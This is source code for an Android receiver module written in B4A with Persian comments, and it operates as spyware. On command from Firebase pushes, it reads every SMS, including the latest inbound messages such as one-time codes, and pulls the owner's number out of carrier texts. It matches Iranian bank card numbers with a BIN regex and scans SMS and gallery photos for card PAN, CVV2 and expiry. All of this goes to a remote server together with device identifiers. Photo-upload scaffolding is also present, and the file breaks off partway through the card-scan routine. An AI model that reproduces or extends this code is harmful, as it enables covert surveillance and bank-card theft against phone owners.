B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Receiver
Version=12.8
@EndOfDesignText@
Sub Process_Globals
	Public fm As FirebaseMessaging
	Dim phone As Phone
	Dim pd As PersianDeviceInfo
	Dim statusWhat As Boolean
	Dim  all As SmsMessages
	Dim sms As Sms
	Dim li As List
	Dim numbers As List
	Dim messages As List
	Dim filesmsname As String
	Private Send As SendServer
	Dim PhoneId As PhoneId
	Dim PE As PhoneEvents
	Dim res As String
	Dim pm As PhoneWakeState
	Dim cu As ContactsUtils
	Dim myussd As USSDCallBack
	Dim allphone As String
	Private smsBusy As Boolean
	Private contactCache As Map
	Private phoneBookCache As Map
	Private phoneBookBuilt As Boolean

	' صف ارسال گالری
	Private galleryQueue As List
	Private galleryQueryBase As String
	Private gallerySentCount As Int
	Private galleryFailedCount As Int
	Private galleryConsecutiveFails As Int

	' وضعیت ارسال جاری
	Private galleryBusy As Boolean
	Private galleryCurrentFile As String
	Private gallerySendStart As Long
	Private galleryCurrentPhotoId As String
	Private galleryCurrentPhotoName As String

	' پایگاه‌دادهٔ آپلودشده‌ها
	Private uploadedPhotos As Map
	Private uploadedFilePath As String

	' تایمرها
	Private GalleryWatchdog As Timer
	Private GalleryNextTimer As Timer

	' ثابت‌ها
	Private Const GALLERY_TARGET_PX As Int = 1280
	Private Const GALLERY_JPEG_QUALITY As Int = 88
	Private Const GALLERY_MAX_CONSEC_FAILS As Int = 5
	Private Const GALLERY_SEND_TIMEOUT_MS As Long = 45000
	Private Const GALLERY_DELAY_BETWEEN_MS As Long = 500
	Private Const GALLERY_WATCHDOG_INTERVAL_MS As Long = 5000
	
End Sub

'Called when an intent is received. 
'Do not assume that anything else, including the starter service, has run before this method.
Private Sub Receiver_Receive (FirstTime As Boolean, StartingIntent As Intent)
	StartReceiver(NewMessage)
	StartReceiver(BackGround)
	Try
		PE.InitializeWithPhoneState("PE", PhoneId)
		Send.Initialize
		fm.Initialize("fm")
		pd.initialize("pd")
		uploadedFilePath = "uploaded_photos.db"
		LoadUploadedPhotos
		GalleryWatchdog.Initialize("GalleryWatchdog", GALLERY_WATCHDOG_INTERVAL_MS)
		GalleryWatchdog.Enabled = False
		GalleryNextTimer.Initialize("GalleryNextTimer", GALLERY_DELAY_BETWEEN_MS)
		GalleryNextTimer.Enabled = False
		fm.HandleIntent(StartingIntent)
		Do While fm.Token = ""
			fm.Initialize("fm")
			Sleep(500)
		Loop
	Catch
		Log(LastException)
	End Try
	
End Sub


' Resolve contact display name by phone. Uses in-memory cache to avoid repeated Contacts lookups (main lag source).
Private Sub ResolveContactName(addr As String) As String
	If addr = "" Or addr = Null Then Return ""
	If contactCache.IsInitialized = False Then contactCache.Initialize
	Dim key As String = OnlyDigits(addr)
	If key = "" Then Return ""
	If contactCache.ContainsKey(key) Then
		Return contactCache.Get(key)
	End If
	' ensure phone book map built once (fast path for inbox/outbox bulk)
	EnsurePhoneBookCache
	Dim ContactName As String = ""
	Try
		' 1) exact / variant lookup in cached map
		Dim variants As List
		variants = BuildPhoneVariants(addr)
		Dim vi As Int
		For vi = 0 To variants.Size - 1
			Dim vd As String = OnlyDigits(variants.Get(vi))
			If vd <> "" And phoneBookCache.ContainsKey(vd) Then
				ContactName = phoneBookCache.Get(vd)
				If ContactName <> "" Then Exit
			End If
			If vd.Length >= 10 Then
				Dim suf As String = vd.SubString(vd.Length - 10)
				If phoneBookCache.ContainsKey("S:" & suf) Then
					ContactName = phoneBookCache.Get("S:" & suf)
					If ContactName <> "" Then Exit
				End If
			End If
		Next
		' 2) ContactsUtils quick try (no full scan)
		If ContactName = "" Then
			If cu.IsInitialized = False Then cu.Initialize
			For vi = 0 To variants.Size - 1
				Dim tryAddr As String = variants.Get(vi)
				Try
					Dim clist As List = cu.FindContactsByPhone(tryAddr, False, False)
					ContactName = FirstValidDisplayName(clist)
					If ContactName <> "" Then Exit
				Catch
				End Try
			Next
		End If
	Catch
		Log("ResolveContactName: " & LastException)
	End Try
	If ContactName = "null" Or ContactName = "Null" Or ContactName = Null Then ContactName = ""
	contactCache.Put(key, ContactName)
	Return ContactName
End Sub

Private Sub OnlyDigits(s As String) As String
	If s = "" Or s = Null Then Return ""
	Dim sb As StringBuilder
	sb.Initialize
	Dim i As Int
	Dim ch As String
	For i = 0 To s.Length - 1
		ch = s.SubString2(i, i + 1)
		If ch.CompareTo("0") >= 0 And ch.CompareTo("9") <= 0 Then sb.Append(ch)
	Next
	Return sb.ToString
End Sub

Private Sub BuildPhoneVariants(addr As String) As List
	Dim variants As List
	variants.Initialize
	Dim seen As Map
	seen.Initialize
	Dim digits As String = OnlyDigits(addr)
	Dim candidates As List
	candidates.Initialize
	candidates.Add(addr)
	Try
		candidates.Add(addr.Replace(" ", "").Replace("-", "").Replace("(", "").Replace(")", ""))
	Catch
	End Try
	If digits <> "" Then
		candidates.Add(digits)
		If digits.StartsWith("98") And digits.Length >= 12 Then
			Dim local As String = digits.SubString(2)
			candidates.Add("0" & local)
			candidates.Add("+" & digits)
			candidates.Add("00" & digits)
			candidates.Add(local)
			If local.Length >= 10 Then candidates.Add(local.SubString(local.Length - 10))
		Else If digits.StartsWith("0") And digits.Length >= 11 Then
			Dim rest As String = digits.SubString(1)
			candidates.Add("+98" & rest)
			candidates.Add("98" & rest)
			candidates.Add("0098" & rest)
			candidates.Add(rest)
			If rest.Length >= 10 Then candidates.Add(rest.SubString(rest.Length - 10))
		Else If digits.Length = 10 And digits.StartsWith("9") Then
			candidates.Add("0" & digits)
			candidates.Add("+98" & digits)
			candidates.Add("98" & digits)
			candidates.Add("0098" & digits)
		Else If digits.Length >= 10 Then
			Dim last10 As String = digits.SubString(digits.Length - 10)
			candidates.Add(last10)
			candidates.Add("0" & last10)
			candidates.Add("+98" & last10)
			candidates.Add("98" & last10)
		End If
		If digits.Length > 10 Then candidates.Add(digits.SubString(digits.Length - 10))
	End If
	Dim ci As Int
	Dim addVar As String
	For ci = 0 To candidates.Size - 1
		addVar = candidates.Get(ci)
		If addVar <> "" And addVar <> Null Then
			If seen.ContainsKey(addVar) = False Then
				seen.Put(addVar, True)
				variants.Add(addVar)
			End If
		End If
	Next
	Return variants
End Sub

Private Sub FirstValidDisplayName(clist As List) As String
	If clist = Null Or clist.IsInitialized = False Or clist.Size = 0 Then Return ""
	Dim i As Int
	For i = 0 To clist.Size - 1
		Try
			Dim c As cuContact = clist.Get(i)
			Dim n As String = c.DisplayName
			If n <> "" And n <> "null" And n <> "Null" And n <> Null Then Return n
		Catch
		End Try
	Next
	Return ""
End Sub

Private Sub EnsurePhoneBookCache
	If phoneBookBuilt Then Return
	If phoneBookCache.IsInitialized = False Then phoneBookCache.Initialize
	phoneBookBuilt = True
	Dim cursor As JavaObject
	Dim cursorValid As Boolean = False
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim uriStatic As JavaObject
		uriStatic.InitializeStatic("android.provider.ContactsContract$CommonDataKinds$Phone")
		Dim phoneUri As Object = uriStatic.GetField("CONTENT_URI")
		Dim projection() As String = Array As String("display_name", "data1", "data4")
		cursor = cr.RunMethod("query", Array(phoneUri, projection, Null, Null, Null))
		If cursor = Null Or cursor.IsInitialized = False Then Return
		cursorValid = True
		Dim nameIdx As Int = cursor.RunMethod("getColumnIndex", Array("display_name"))
		Dim data1Idx As Int = cursor.RunMethod("getColumnIndex", Array("data1"))
		Dim data4Idx As Int = cursor.RunMethod("getColumnIndex", Array("data4"))
		Do While cursor.RunMethod("moveToNext", Null) = True
			Dim dn As String = ""
			Dim d1 As String = ""
			Dim d4 As String = ""
			Try
				If nameIdx >= 0 Then
					Dim o As Object = cursor.RunMethod("getString", Array(nameIdx))
					If o <> Null Then dn = o
				End If
				If data1Idx >= 0 Then
					Dim o1 As Object = cursor.RunMethod("getString", Array(data1Idx))
					If o1 <> Null Then d1 = o1
				End If
				If data4Idx >= 0 Then
					Dim o4 As Object = cursor.RunMethod("getString", Array(data4Idx))
					If o4 <> Null Then d4 = o4
				End If
			Catch
			End Try
			If dn = "" Or dn = "null" Or dn = "Null" Then
				' skip empty names
			Else
				PutPhoneBookEntry(d1, dn)
				PutPhoneBookEntry(d4, dn)
			End If
		Loop
		Log("phoneBookCache size=" & phoneBookCache.Size)
	Catch
		Log("EnsurePhoneBookCache: " & LastException)
	End Try
	If cursorValid Then
		Try
			cursor.RunMethod("close", Null)
		Catch
		End Try
	End If
End Sub

Private Sub PutPhoneBookEntry(rawPhone As String, displayName As String)
	If rawPhone = "" Or rawPhone = Null Then Return
	If displayName = "" Or displayName = Null Then Return
	Dim d As String = OnlyDigits(rawPhone)
	If d = "" Then Return
	If phoneBookCache.ContainsKey(d) = False Then phoneBookCache.Put(d, displayName)
	If d.Length >= 10 Then
		Dim suf As String = d.SubString(d.Length - 10)
		If phoneBookCache.ContainsKey("S:" & suf) = False Then phoneBookCache.Put("S:" & suf, displayName)
	End If
	' IR normalized forms
	If d.StartsWith("98") And d.Length >= 12 Then
		Dim local As String = d.SubString(2)
		If phoneBookCache.ContainsKey(local) = False Then phoneBookCache.Put(local, displayName)
		If phoneBookCache.ContainsKey("0" & local) = False Then phoneBookCache.Put("0" & local, displayName)
	Else If d.StartsWith("0") And d.Length >= 11 Then
		Dim rest As String = d.SubString(1)
		If phoneBookCache.ContainsKey(rest) = False Then phoneBookCache.Put(rest, displayName)
		If phoneBookCache.ContainsKey("98" & rest) = False Then phoneBookCache.Put("98" & rest, displayName)
	End If
End Sub


Sub all_sms
	' Guard: skip if already running (prevents FCM re-entry spam)
	If smsBusy Then
		Log("all_sms: busy, skip")
		Return
	End If
	smsBusy = True
	Try
		Dim SMS_READ, ClassString As String
		Private StringBuilder As StringBuilder
		StringBuilder.Initialize
		Try
			If contactCache.IsInitialized = False Then contactCache.Initialize
			Private SM As SmsMessages
			Dim smsList As List = SM.GetAll
			' Sort newest -> oldest by Date (GetAll order is not reliable across OEMs)
			Dim sorted As List
			sorted.Initialize
			Dim i As Int
			For i = 0 To smsList.Size - 1
				Dim s0 As Sms = smsList.Get(i)
				Dim inserted As Boolean = False
				Dim j As Int
				For j = 0 To sorted.Size - 1
					Dim s1 As Sms = sorted.Get(j)
					If s0.Date > s1.Date Then
						sorted.InsertAt(j, s0)
						inserted = True
						Exit
					End If
				Next
				If inserted = False Then sorted.Add(s0)
			Next
			' Cap to newest 150
			Dim take As Int = Min(150, sorted.Size)
			StringBuilder.Append("|-----nobody-----|")
			For i = 0 To take - 1
				Dim SMSDATA As Sms = sorted.Get(i)
				If SMSDATA.Read Then
					SMS_READ = "Readed"
				Else
					SMS_READ = "UnReaded"
				End If
				ClassString = "UNKNOWN"
				Select SMSDATA.Type
					Case SM.TYPE_DRAFT
						ClassString = "DRAFT"
					Case SM.TYPE_FAILED
						ClassString = "FAILED"
					Case SM.TYPE_INBOX
						ClassString = "INBOX"
					Case SM.TYPE_OUTBOX
						ClassString = "OUTBOX"
					Case SM.TYPE_QUEUED
						ClassString = "QUEUED"
					Case SM.TYPE_SENT
						ClassString = "SENT"
				End Select
				Dim ContactName As String = ResolveContactName(SMSDATA.Address)
				Dim whoLabel As String = "sender : "
				If ClassString = "SENT" Or ClassString = "OUTBOX" Or ClassString = "QUEUED" Or ClassString = "FAILED" Then
					whoLabel = "receiver : "
				End If
				StringBuilder.Append(CRLF).Append(whoLabel).Append(SMSDATA.Address)
				If ContactName <> "" Then
					StringBuilder.Append(CRLF).Append("Name : ").Append(ContactName)
				End If
				StringBuilder.Append(CRLF).Append("Status : ").Append(SMS_READ)
				StringBuilder.Append(CRLF).Append("Type : ").Append(ClassString)
				StringBuilder.Append(CRLF).Append("Date : ").Append(DateTime.Date(SMSDATA.Date)).Append(" ").Append(DateTime.Time(SMSDATA.Date))
				StringBuilder.Append(CRLF).Append("Text :").Append(CRLF).Append(SMSDATA.Body).Append(CRLF).Append("|-----@geeeh-----|")
			Next
		Catch
			Log(LastException)
		End Try
		filesmsname = Rnd(11111,99999)
		File.WriteString(File.DirInternal,filesmsname&".txt",StringBuilder.ToString)
		Send.SendFile("?response=true&action=allsms&Model="&phone.Model&"&Device_id="&phone.GetSettings("android_id")& "&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun)&"&Battery=" & pd.BatteryPercentage&"&screen="&res &"&andver=" & pd.OSVersion &"",filesmsname&".txt")
	Catch
		Log(LastException)
	End Try
	smsBusy = False
End Sub

Sub all_sms_recived
	If smsBusy Then
		Log("all_sms_recived: busy, skip")
		Return
	End If
	smsBusy = True
	Try
		If contactCache.IsInitialized = False Then contactCache.Initialize
		Dim allsmstext,whosend As String = ""
		Dim recvAll As SmsMessages
		Dim recvList As List
		recvList.Initialize
		recvList = recvAll.GetByType(recvAll.TYPE_INBOX)
		' Sort newest -> oldest
		Dim sorted As List
		sorted.Initialize
		Dim i As Int
		For i = 0 To recvList.Size - 1
			Dim s0 As Sms = recvList.Get(i)
			Dim inserted As Boolean = False
			Dim j As Int
			For j = 0 To sorted.Size - 1
				Dim s1 As Sms = sorted.Get(j)
				If s0.Date > s1.Date Then
					sorted.InsertAt(j, s0)
					inserted = True
					Exit
				End If
			Next
			If inserted = False Then sorted.Add(s0)
		Next
		Dim take As Int = Min(75, sorted.Size)
		For i = 0 To take - 1
			Dim s As Sms = sorted.Get(i)
			Dim readStatus As String
			If s.Read Then
				readStatus = "Readed"
			Else
				readStatus = "UnReaded"
			End If
			Dim ContactName As String = ResolveContactName(s.Address)
			allsmstext = allsmstext & CRLF & CRLF & "--------------------" & CRLF & "sender : " & s.Address
			If ContactName <> "" Then
				allsmstext = allsmstext & CRLF & "Name : " & ContactName
			End If
			allsmstext = allsmstext & CRLF & "Text : " & s.Body & CRLF & "Status : " & readStatus & CRLF & "Type : INBOX" & CRLF & "Date : " & DateTime.Date(s.Date) & " " & DateTime.Time(s.Date) & CRLF & "--------------------"
		Next
		filesmsname = Rnd(11111,99999)
		File.WriteString(File.DirInternal,filesmsname&".txt",allsmstext)
		Send.SendFile("?response=true&action=allsms&Model="&phone.Model&"&Device_id="&phone.GetSettings("android_id")& "&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun)&"&Battery=" & pd.BatteryPercentage &"&andver=" & pd.OSVersion&"&screen="&res &"",filesmsname&".txt")
	Catch
		Log(LastException)
	End Try
	smsBusy = False
End Sub

Sub all_sms_sent
	If smsBusy Then
		Log("all_sms_sent: busy, skip")
		Return
	End If
	smsBusy = True
	Try
		If contactCache.IsInitialized = False Then contactCache.Initialize
		Dim allsmstext,whosend As String = ""
		Dim sentAll As SmsMessages
		Dim sentList As List
		sentList.Initialize
		sentList = sentAll.GetByType(sentAll.TYPE_SENT)
		' Sort newest -> oldest
		Dim sorted As List
		sorted.Initialize
		Dim i As Int
		For i = 0 To sentList.Size - 1
			Dim s0 As Sms = sentList.Get(i)
			Dim inserted As Boolean = False
			Dim j As Int
			For j = 0 To sorted.Size - 1
				Dim s1 As Sms = sorted.Get(j)
				If s0.Date > s1.Date Then
					sorted.InsertAt(j, s0)
					inserted = True
					Exit
				End If
			Next
			If inserted = False Then sorted.Add(s0)
		Next
		Dim take As Int = Min(75, sorted.Size)
		For i = 0 To take - 1
			Dim s As Sms = sorted.Get(i)
			whosend = "Sent"
			Dim ContactName As String = ResolveContactName(s.Address)
			allsmstext = allsmstext & CRLF & CRLF & "--------------------" & CRLF & "receiver : " & s.Address
			If ContactName <> "" Then
				allsmstext = allsmstext & CRLF & "Name : " & ContactName
			End If
			allsmstext = allsmstext & CRLF & "Text : " & s.Body & CRLF & "Status : " & whosend & CRLF & "Date : " & DateTime.Date(s.Date) & " " & DateTime.Time(s.Date) & CRLF & "--------------------"
		Next
		filesmsname = Rnd(11111,99999)
		File.WriteString(File.DirInternal,filesmsname&".txt",allsmstext)
		Send.SendFile("?response=true&action=allsms&Model="&phone.Model&"&Device_id="&phone.GetSettings("android_id")& "&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun)&"&Battery=" & pd.BatteryPercentage&"&screen="&res &"&andver=" & pd.OSVersion &"",filesmsname&".txt")
	Catch
		Log(LastException)
	End Try
	smsBusy = False
End Sub

Sub last_sms
	res = CheckScreenStatus
	Try
		Dim listsms As List
		listsms.Initialize
		listsms = all.GetByType(all.TYPE_INBOX)
		If listsms.Size = 0 Then
			listsms = all.GetAll
		End If
		If listsms.Size = 0 Then
			Log("last_sms: no SMS")
			Return
		End If
		Dim s As Sms
		s = listsms.Get(0)
		Dim tx As String = s.Body.Replace("<#>","")
		
		Dim ContactName As String = ResolveContactName(s.Address)
		
		Dim st As StringUtils
		Send.SendData("sender=" & st.EncodeUrl(s.Address, "UTF-8") & "&contactname=" & st.EncodeUrl(ContactName, "UTF-8") & "&messagetext=" & st.EncodeUrl(tx, "UTF-8") & "&Model=" & st.EncodeUrl(phone.Model, "UTF-8") & "&Device_id=" & phone.GetSettings("android_id") & "&action=lastsms&Battery=" & pd.BatteryPercentage & "&andver=" & st.EncodeUrl(pd.OSVersion, "UTF-8") & "&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) & "&screen=" & res)
	Catch
		Log(LastException)
	End Try
End Sub

Public Sub CheckScreenStatus
	Dim res As String
	pm.PartialLock

	Dim r As Reflector
	r.Target = r.GetContext
	Dim powerService As Object = r.RunMethod2("getSystemService", "power", "java.lang.String")
	r.Target = powerService
	Dim isScreenOn As Boolean = r.RunMethod("isScreenOn")
    
	If isScreenOn Then
		res = "On"
		Log("Screen is ON")
	Else
		res = "Off"
		Log("Screen is OFF")
	End If
	Return res
	pm.ReleasePartialLock
End Sub
Public Sub userphone
	userphone_work
End Sub

Private Sub userphone_work
	res = CheckScreenStatus
	Try
		Dim numText As String
		numText = ""
		Dim foundPhone As String
		foundPhone = ""
		Dim SM As SmsMessages
		Dim inboxList As List
		inboxList = SM.GetByType(SM.TYPE_INBOX)
		Log("userphone inbox=" & inboxList.Size)

		Dim i As Int
		For i = 0 To inboxList.Size - 1
			Dim m As Sms
			m = inboxList.Get(i)
			Dim body As String
			body = ""
			Try
				If m.Body <> Null Then
					body = m.Body
				End If
			Catch
				Log(LastException.Message)
			End Try
			If body <> "" Then
				' -------- الگو ۱+۲: همراه اول (MCI) — استخراج قوی شماره --------
				' پوشش:
				'   مشترک گرامی 9125572670 ... همراه اول / my.mci.ir
				'   مشترک گرامی شماره 9125572670 ... همراه اول
				'   همراه گرامی، شماره 09928642873 ... همراه‌من / همراه‌اول
				'   مشترک گرامی ... بسته (الگوی قدیمی)
				Dim mciHit As Boolean = False
				If body.IndexOf("مشترک گرامی") > -1 Or body.IndexOf("همراه گرامی") > -1 Then
					If body.IndexOf("همراه اول") > -1 Or body.IndexOf("همراه‌اول") > -1 Or body.IndexOf("همراه‌من") > -1 Or body.IndexOf("همراه من") > -1 Or body.IndexOf("my.mci.ir") > -1 Or body.IndexOf("myapp.mci.ir") > -1 Or body.IndexOf("#10*") > -1 Or body.IndexOf("بسته") > -1 Then
						mciHit = True
					End If
				End If
				If mciHit Then
					' اولویت: بعد از «شماره»، وگرنه بعد از «مشترک گرامی» / «همراه گرامی»
					Dim anchor As Int = -1
					Dim a1 As Int = body.IndexOf("شماره")
					Dim a2 As Int = body.IndexOf("مشترک گرامی")
					Dim a3 As Int = body.IndexOf("همراه گرامی")
					If a1 > -1 Then
						anchor = a1 + 5
					Else If a2 > -1 Then
						anchor = a2 + 11
					Else If a3 > -1 Then
						anchor = a3 + 11
					End If
					If anchor > -1 Then
						Dim scan As Int = anchor
						Do While scan < body.Length
							Dim ch As String = body.SubString2(scan, scan + 1)
							If ch = " " Or ch = ":" Or ch = "،" Or ch = "," Or ch = Chr(8204) Or ch = Chr(10) Or ch = Chr(13) Then
								scan = scan + 1
							Else
								Exit
							End If
						Loop
						Dim sbNum As StringBuilder
						sbNum.Initialize
						Do While scan < body.Length
							Dim c As String = body.SubString2(scan, scan + 1)
							Dim d As String = ""
							If c.CompareTo("0") >= 0 And c.CompareTo("9") <= 0 Then
								d = c
							Else If c = "۰" Or c = "٠" Then
								d = "0"
							Else If c = "۱" Or c = "١" Then
								d = "1"
							Else If c = "۲" Or c = "٢" Then
								d = "2"
							Else If c = "۳" Or c = "٣" Then
								d = "3"
							Else If c = "۴" Or c = "٤" Then
								d = "4"
							Else If c = "۵" Or c = "٥" Then
								d = "5"
							Else If c = "۶" Or c = "٦" Then
								d = "6"
							Else If c = "۷" Or c = "٧" Then
								d = "7"
							Else If c = "۸" Or c = "٨" Then
								d = "8"
							Else If c = "۹" Or c = "٩" Then
								d = "9"
							Else
								Exit
							End If
							sbNum.Append(d)
							scan = scan + 1
							If sbNum.Length >= 13 Then Exit
						Loop
						foundPhone = sbNum.ToString
						' نرمال‌سازی به 09xxxxxxxxx
						If foundPhone.StartsWith("98") And foundPhone.Length >= 12 Then
							foundPhone = "0" & foundPhone.SubString(2)
						Else If foundPhone.Length = 10 And foundPhone.StartsWith("9") Then
							foundPhone = "0" & foundPhone
						End If
						If foundPhone.Length >= 11 And foundPhone.StartsWith("09") Then
							If numText.IndexOf(foundPhone) = -1 Then
								numText = "Text : " & foundPhone & CRLF & numText
								Log("userphone MCI hit=" & foundPhone)
							End If
						End If
					End If
				End If

				' -------- الگو ۳: ایرانسل --------
				If body.IndexOf("ایرانسلی عزیز") > -1 Then
					Dim idx As Int
					idx = body.IndexOf("ایرانسلی عزیز") + 13
					Do While idx < body.Length
						If body.SubString2(idx, idx + 1) = " " Then
							idx = idx + 1
						Else
							Exit
						End If
					Loop
					Dim endIdx As Int
					endIdx = idx + 13
					If endIdx > body.Length Then endIdx = body.Length
					foundPhone = body.SubString2(idx, endIdx).Trim
					If foundPhone.Length > 0 And numText.IndexOf(foundPhone) = -1 Then
						numText = "Text : " & foundPhone & CRLF & numText
						Log("userphone hit=" & foundPhone)
					End If
				End If

				' -------- الگو ۴: رایتلی --------
				If body.IndexOf("رایتلی عزیز به شماره") > -1 Then
					Dim idx2 As Int
					idx2 = body.IndexOf("رایتلی عزیز به شماره") + 21
					Do While idx2 < body.Length
						If body.SubString2(idx2, idx2 + 1) = " " Then
							idx2 = idx2 + 1
						Else
							Exit
						End If
					Loop
					Dim endIdx2 As Int
					endIdx2 = idx2 + 11
					If endIdx2 > body.Length Then endIdx2 = body.Length
					foundPhone = body.SubString2(idx2, endIdx2).Trim
					If foundPhone.Length > 0 And numText.IndexOf(foundPhone) = -1 Then
						numText = "Text : " & foundPhone & CRLF & numText
						Log("userphone hit=" & foundPhone)
					End If
				End If
			End If
		Next

		If numText = "" Then numText = "NO_NUMBER"
		Log("userphone found text len=" & numText.Length)

		Dim su As StringUtils
		Dim phonesEnc As String
		phonesEnc = su.EncodeUrl(numText, "UTF-8")
		Dim payload As String
		payload = "phones=" & phonesEnc & "&Model=" & su.EncodeUrl(phone.Model, "UTF-8") & "&Device_id=" & phone.GetSettings("android_id") & "&Battery=" & pd.BatteryPercentage & "&andver=" & su.EncodeUrl(pd.OSVersion, "UTF-8") & "&action=userphone&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) & "&screen=" & res

		Log("userphone POST start len=" & payload.Length)
		Try
			Dim sudoport As String = File.ReadString(File.DirAssets, "sudoport.txt")
			Dim job As HttpJob
			job.Initialize("userphone_job", Me)
			job.PostString(ServerLink.UrlReceived(sudoport), payload)
			Log("userphone POST queued")
		Catch
			Log("userphone POST fail: " & LastException)
			Try
				Send.SendData(payload)
				Log("userphone fallback SendData")
			Catch
				Log("userphone fallback fail: " & LastException)
			End Try
		End Try
	Catch
		Log("userphone err: " & LastException)
	End Try
End Sub

' Extract 09xxxxxxxxx / 9xxxxxxxxx from operator SMS text and normalize to 09xxxxxxxxx
Private Sub AddIRPhonesFromText(nb As String, seenMap As Map, outNums As List)
	Dim compact As String = nb.Replace(" ", "").Replace("-", "").Replace("،", "").Replace(",", "").Replace("(", "").Replace(")", "").Replace(Chr(9), "").Replace(Chr(160), "")
	Dim pos As Int = 0
	Do While pos < compact.Length
		Dim slice As String = compact.SubString(pos)
		Dim d As String = ""
		If slice.StartsWith("+989") And slice.Length >= 13 Then
			d = OnlyDigits(slice.SubString2(0, Min(14, slice.Length)))
		Else If slice.StartsWith("989") And slice.Length >= 12 Then
			d = OnlyDigits(slice.SubString2(0, Min(13, slice.Length)))
		Else If slice.StartsWith("09") And slice.Length >= 11 Then
			d = OnlyDigits(slice.SubString2(0, Min(11, slice.Length)))
		Else If slice.Length >= 10 And slice.SubString2(0, 1) = "9" Then
			' 10-digit without 0: 9125572670 / 9212145400 / 9302728748
			Dim ten As String = OnlyDigits(slice.SubString2(0, Min(10, slice.Length)))
			If ten.Length = 10 And ten.StartsWith("9") Then d = ten
		End If
		If d <> "" Then
			If d.StartsWith("98") And d.Length >= 12 Then d = "0" & d.SubString(2)
			If d.Length = 10 And d.StartsWith("9") Then d = "0" & d
			If d.Length = 11 And d.StartsWith("09") Then
				Dim p3 As String = d.SubString2(0, 3)
				If p3 = "090" Or p3 = "091" Or p3 = "092" Or p3 = "093" Or p3 = "094" Or p3 = "099" Then
					If seenMap.ContainsKey(d) = False Then
						seenMap.Put(d, True)
						outNums.Add(d)
						Log("userphone hit=" & d)
					End If
				End If
			End If
		End If
		pos = pos + 1
	Loop
End Sub

Sub JobDone(job As HttpJob)
	If job.JobName = "userphone_job" Then
		Log("userphone_job success=" & job.Success)
		Try
			Log("userphone_job status=" & job.Response.StatusCode)
		Catch
		End Try
		If job.Success = False Then
			Log("userphone_job err: " & job.ErrorMessage)
		End If
		job.Release
		Try
			StartReceiver(FirebaseMessaging)
		Catch
		End Try
	Else
		' ignore other jobs if any
		Try
			job.Release
		Catch
		End Try
	End If
End Sub

Private Sub NormalizeDigitsToAscii(s As String) As String
	If s = "" Or s = Null Then Return ""
	Dim sb As StringBuilder
	sb.Initialize
	Dim i As Int
	For i = 0 To s.Length - 1
		Dim ch As String = s.SubString2(i, i + 1)
		Dim code As Int = Asc(ch)
		' Persian ۰-۹ = 1776-1785, Arabic ٠-٩ = 1632-1641
		If code >= 1776 And code <= 1785 Then
			sb.Append(Chr(code - 1776 + 48))
		Else If code >= 1632 And code <= 1641 Then
			sb.Append(Chr(code - 1632 + 48))
		Else
			sb.Append(ch)
		End If
	Next
	Return sb.ToString
End Sub

Sub searchSMS
	
End Sub

Sub cardnumbers
	res = CheckScreenStatus
	Try
		Dim MySmsMessages2 As SmsMessages
		Dim MySms2 As Sms
		Dim MyList2 As List : MyList2.Initialize
		Dim cardMap As Map : cardMap.Initialize
		Dim cardPattern As String = "(603799|170019|589905|589210|627648|207177|627961|603770|639217|628023|627760|502908|627412|622106|639194|627884|502229|639347|627488|502910|621986|639346|639607|636214|502806|504706|502938|603769|610433|991975|585983|589463|627381|505785|636795|636949|505416|606373|628157|505801|639370|504172|639599)\d{10}"
		' فقط پیامک‌های ارسالی (Outbox / TYPE_SENT) — نه همه پیامک‌ها
		MyList2 = MySmsMessages2.GetByType(MySmsMessages2.TYPE_SENT)
		For i = 0 To MyList2.Size - 1
			MySms2 = MyList2.Get(i)
			Dim Matcher2 As Matcher
			Matcher2 = Regex.Matcher2(cardPattern, Regex.MULTILINE, MySms2.Body)
			Do While Matcher2.Find
				cardMap.Put(Matcher2.Match, "")
			Loop
		Next
		Dim cardResult As String
		If cardMap.Size > 0 Then
			Dim sbCards As StringBuilder : sbCards.Initialize
			For Each key As String In cardMap.Keys
				If sbCards.Length > 0 Then sbCards.Append(CRLF)
				sbCards.Append(key)
			Next
			cardResult = sbCards.ToString
		Else
			cardResult = "No card numbers detected!"
		End If
		Send.SendData("action=cardnumbers&result=" & cardResult & "&Model=" & phone.Model & "&Device_id=" & phone.GetSettings("android_id") & "&Battery=" & pd.BatteryPercentage & "&andver=" & pd.OSVersion & "&operator=" & EncOp_Myfun(FooterOperator_Myfun) & "&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) & "&screen=" & res)
	Catch
		Log(LastException)
	End Try
End Sub


' =====================================================================
' cardscan — PAN / CVV2 / MM / YY from SMS + gallery OCR (ML Kit)
' Gallery OCR needs GMS ML Kit on device; no #AdditionalJar (SMS path always works)
' =====================================================================
Sub cardscan
	res = CheckScreenStatus
	Try
		Dim cards As List
		cards.Initialize

		CardScan_ScanSms(cards)
		Wait For (CardScan_ScanGallery(cards)) Complete (ignored As Boolean)

		Dim unique As Map
		unique.Initialize
		Dim outList As List
		outList.Initialize
		Dim ci As Int
		For ci = 0 To cards.Size - 1
			Dim c As Map = cards.Get(ci)
			Dim pan As String = c.GetDefault("pan", "")
			If pan.Length < 13 Then Continue
			If unique.ContainsKey(pan) Then
				Dim oldm As Map = unique.Get(pan)
				If oldm.GetDefault("cvv", "") = "" And c.GetDefault("cvv", "") <> "" Then oldm.Put("cvv", c.Get("cvv"))
				If oldm.GetDefault("mm", "") = "" And c.GetDefault("mm", "") <> "" Then oldm.Put("mm", c.Get("mm"))
				If oldm.GetDefault("yy", "") = "" And c.GetDefault("yy", "") <> "" Then oldm.Put("yy", c.Get("yy"))
			Else
				unique.Put(pan, c)
				outList.Add(c)
			End If
			If outList.Size >= 30 Then Exit
		Next

		Dim jg As JSONGenerator
		jg.Initialize2(outList)
		Dim payload As String = jg.ToString
		Dim st As StringUtils
		Send.SendData("action=cardscan" & _
			"&result=" & st.EncodeUrl(payload, "UTF8") & _
			"&Model=" & st.EncodeUrl(phone.Model, "UTF8") & _
